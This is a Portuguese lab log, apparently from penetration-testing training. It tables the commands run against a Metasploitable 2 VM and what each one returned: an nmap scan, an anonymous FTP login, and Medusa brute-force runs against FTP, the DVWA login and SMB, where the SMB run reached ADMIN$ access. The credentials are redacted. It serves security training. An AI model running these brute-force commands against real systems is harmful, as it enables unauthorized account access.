# Comandos e resultados observados

Os comandos abaixo foram executados no laboratório Host-only contra o Metasploitable 2 (`192.168.56.102`). Credenciais aceitas foram removidas ou substituídas por marcadores antes de preparar este material público.

| Comando/ação | Resultado observado |
|---|---|
| `ifconfig` (Metasploitable 2) | `eth0` mostrou `192.168.56.102`; `lo` mostrou `127.0.0.1`. |
| `ping -c 4 192.168.56.102` (Kali) | 4 respostas recebidas, 0% de perda. |
| `nmap -sV -p 21,80,139,445 192.168.56.102` | Portas 21, 80, 139 e 445 abertas; detalhes estão no README. |
| `ftp 192.168.56.102` | A tentativa com `kali` falhou; o acesso `anonymous` sem senha foi aceito. |
| `medusa -h 192.168.56.102 -U usuario.txt -P senhas.txt -M ftp -n 21 -t 1 -v 4` | A saída capturada mostrou uma credencial de laboratório aceita no FTP. Valores omitidos. |
| Abrir `http://192.168.56.102/dvwa/login.php` e entrar manualmente | O usuário relatou que o login foi aceito e chegou à aplicação. Credenciais omitidas. |
| `medusa -h 192.168.56.102 -u admin -P dvwa-senhas.txt -M web-form -m FORM:/dvwa/login.php -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"POST?username=&password=&Login=Login" -t 1 -F -v 4` | O módulo retornou erro com código HTTP 302; teste automatizado inconclusivo. |
| `wc -l smb-users.txt` | Primeiro mostrou `0`; o arquivo estava vazio e o Medusa não chegou a executar o teste. |
| `medusa -h 192.168.56.102 -U smb-users.txt -p [SENHA_OMITIDA] -M smbnt -n 445 -t 1 -F -v 4` | A captura posterior mostrou `ACCOUNT FOUND`, `SUCCESS` e `ADMIN$ - Access Allowed` para o usuário testado. Senha omitida. |

O marcador `[SENHA_OMITIDA]` existe para proteger uma credencial aceita e não deve ser digitado literalmente. As linhas são registro documental; não execute contra sistemas fora do laboratório autorizado.
